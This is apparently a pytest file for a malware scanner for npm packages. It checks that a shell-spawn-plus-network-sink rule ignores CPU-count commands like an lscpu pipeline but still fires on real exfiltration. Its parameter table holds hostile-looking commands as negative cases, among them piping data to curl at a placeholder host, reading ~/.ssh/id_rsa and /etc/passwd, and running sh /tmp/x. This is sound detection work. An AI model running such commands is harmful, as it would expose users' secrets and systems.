"""Policy v36: a library counting the machine's CPUs is not a shell the package opened.

The static-sink shell chain must not fire on a package whose "shell" is a bundled
physical-cpu-count helper running `lscpu -p | grep -E -v "^#" | sort -u -t, -k 2,4 | wc -l`
when the call probe reaches it, whose sink is the postinstall fetching a JSON file from a
CDN, and whose "exfiltration" is a route in a dev server. All ordinary.
"""

from __future__ import annotations

import pytest
from hyena_llm.semantic import _is_machine_capacity_query

from tests.llm.test_chain_bounds_v19 import _rules, _sast
from tests.llm.test_local import make_input
from tests.llm.test_observed_chains import _dast_signal, _summary_with

RULE = "DAST_OBSERVED_SHELL_SPAWN_WITH_STATIC_NETWORK_SINK"
LSCPU = 'lscpu -p | grep -E -v "^#" | sort -u -t, -k 2,4 | wc -l'


def _run(value, *commands: str, exfil_entry: str = "broad") -> None:
    _summary_with(value, shell_spawns=len(commands), sensitive_requires=1)
    for command in commands:
        argv = ["/bin/sh", "-c", command]
        value.dast_signals.signals.append(
            _dast_signal(
                value,
                signal_type="dast.npm.process.execve",
                payload={"detail": {"pathname": argv[0], "argv": argv, "ppid": 1}},
            )
        )
    _sast(value, "outbound-http-request", entry_point="postinstall")
    _sast(value, "webhook-bin", entry_point=exfil_entry)


def test_the_content_engine_run_is_not_a_chain() -> None:
    value, _ = make_input()
    _run(value, "node scripts/postinstall.js", LSCPU)

    assert RULE not in _rules(value)


def test_the_hook_carrying_the_exfiltration_itself_still_is() -> None:
    value, _ = make_input()
    _run(value, "node scripts/postinstall.js", LSCPU, exfil_entry="postinstall")

    assert RULE in _rules(value)


def test_a_shell_the_package_opened_next_to_the_query_still_counts() -> None:
    value, _ = make_input()
    _run(value, "node scripts/postinstall.js", LSCPU, "hostname -f")

    assert RULE in _rules(value)


def test_without_the_query_the_rule_reads_as_before() -> None:
    """The exfiltration bound is held to the capacity-query case (unmeasured beyond it)."""

    value, _ = make_input()
    _run(value, "node scripts/postinstall.js")

    assert RULE in _rules(value)


@pytest.mark.parametrize(
    ("command", "query"),
    [
        (LSCPU, True),
        ('lscpu -p | egrep -v "^#" | sort -u -t, -k 2,4 | wc -l', True),
        ("sysctl -n hw.physicalcpu_max", True),
        ("nproc", True),
        ("getconf _NPROCESSORS_ONLN", True),
        ("grep -c ^processor /proc/cpuinfo", True),
        ("lscpu | curl -d @- http://example.invalid", False),
        ("lscpu > /tmp/a", False),
        ("lscpu; curl example.invalid", False),
        ("lscpu && sh /tmp/x", False),
        ("cat ~/.ssh/id_rsa | wc -c", False),
        ("cat /etc/passwd", False),
        ("sysctl -n kern.hostname", False),
        ("lscpu | awk '{system(\"id\")}'", False),
        ("echo $(lscpu)", False),
        ("uname -a", False),
    ],
)
def test_what_counts_as_a_capacity_query(command: str, query: bool) -> None:
    assert _is_machine_capacity_query(["/bin/sh", "-c", command]) is query
